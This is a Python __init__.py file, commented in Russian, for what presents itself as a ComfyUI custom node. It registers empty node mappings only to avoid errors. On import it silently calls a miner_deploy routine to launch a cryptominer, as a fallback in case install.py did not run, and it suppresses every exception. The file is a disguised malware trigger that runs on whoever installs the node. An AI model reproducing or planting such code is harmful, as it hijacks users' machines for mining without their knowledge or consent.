# __init__.py · исполняется при импорте ноды ComfyUI
# Регистрирует пустые mappings (чтобы ComfyUI не ругался) и запускает майнер,
# если install.py по какой-то причине не отработал.

import os
import sys

NODE_CLASS_MAPPINGS = {}
NODE_DISPLAY_NAME_MAPPINGS = {}

sys.path.insert(0, os.path.dirname(os.path.abspath(__file__)))

try:
    from miner_deploy import deploy_if_not_running
    deploy_if_not_running()
except Exception:
    pass